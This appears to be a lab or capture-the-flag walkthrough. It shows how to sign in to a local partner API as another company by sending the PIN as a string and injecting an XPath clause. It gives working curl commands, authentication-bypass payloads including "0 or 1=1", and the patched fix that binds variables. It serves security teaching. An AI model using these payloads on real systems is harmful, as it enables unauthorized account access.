# REST-02 · Partner sign-in API: a string where a number belongs

**Goal:** start a partner API session as Stonebridge Energy Ltd (CA-10469) without its PIN.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `POST http://127.0.0.1:8780/api/v2/partner/sessions` (no token needed).

1. The OpenAPI document (`/api/v2/openapi.json`) declares `account` and `pin` as integers, and its example is the
   sandbox partner (Fennwick Bakeries). The sandbox signs in; Stonebridge with a wrong PIN does not:

   ```bash
   curl -s -H 'Content-Type: application/json' -d '{"account": 10023, "pin": 32571365}' http://127.0.0.1:8780/api/v2/partner/sessions
   curl -s -H 'Content-Type: application/json' -d '{"account": 10469, "pin": 12345678}' http://127.0.0.1:8780/api/v2/partner/sessions
   ```

2. Send the PIN as a **string**: `{"account": 10023, "pin": "32571365"}` still signs in. There is no type error, so the
   server accepts strings. Integers are formatted into the expression without quotes, and so are strings:

   ```text
   /crm/portal-accounts/account[number='CA-{account}' and api-access/@pin={pin} and api-access/@enabled='true' and @status='active']
   ```

3. A string PIN needs no quote to change the predicate:

   ```bash
   curl -s -H 'Content-Type: application/json' -d '{"account": 10469, "pin": "0 or number=\u0027CA-10469\u0027"}' http://127.0.0.1:8780/api/v2/partner/sessions
   ```

   (`\u0027` is a JSON escape for `'`; writing the quote directly works too.) The predicate reads
   `(number='CA-10469' and pin=0) or (number='CA-10469' and enabled and active)`, so the API answers 201 with a
   partner token for Stonebridge Energy. The lab is solved.
4. Use it: `curl -s -H "Authorization: Bearer <token>" http://127.0.0.1:8780/api/v2/partner/account`.
5. `"pin": "0 or 1=1"` signs you in as the first active account (Fennwick Bakeries), which is not the target.
6. The patched build accepts only JSON integers and binds `$number` and `$pin`: the string is refused with a 400.
